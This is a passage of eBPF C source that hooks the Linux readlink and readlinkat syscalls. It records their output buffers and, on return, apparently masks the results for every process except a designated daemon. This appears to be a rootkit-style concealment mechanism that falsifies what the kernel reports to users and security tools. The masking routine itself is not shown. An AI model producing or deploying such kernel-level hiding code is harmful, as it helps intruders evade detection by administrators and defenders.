	bpf_map_delete_elem(&rl_args_map, &id);
}

SEC("kprobe/__x64_sys_readlink")
int kp_readlink(struct pt_regs_x86 *ctx)
{
	struct pt_regs_x86 in = {};
	__u64 id = bpf_get_current_pid_tgid();

	if (current_is_daemon())
		return 0;
	if (bpf_probe_read(&in, sizeof(in), (void *)ctx->di))
		return 0;
	rl_save(in.di, in.si, (__u32)in.dx, id);
	return 0;
}

SEC("kretprobe/__x64_sys_readlink")
int kr_readlink(struct pt_regs_x86 *ctx)
{
	if (!current_is_daemon())
		rl_mask(ctx);
	return 0;
}

SEC("kprobe/__x64_sys_readlinkat")
int kp_readlinkat(struct pt_regs_x86 *ctx)
{
	struct pt_regs_x86 in = {};
	__u64 id = bpf_get_current_pid_tgid();

	if (current_is_daemon())
		return 0;
	if (bpf_probe_read(&in, sizeof(in), (void *)ctx->di))
		return 0;
	rl_save(in.si, in.dx, (__u32)in.r10, id);
	return 0;
}

SEC("kretprobe/__x64_sys_readlinkat")
int kr_readlinkat(struct pt_regs_x86 *ctx)
{
	if (!current_is_daemon())
		rl_mask(ctx);
	return 0;
}

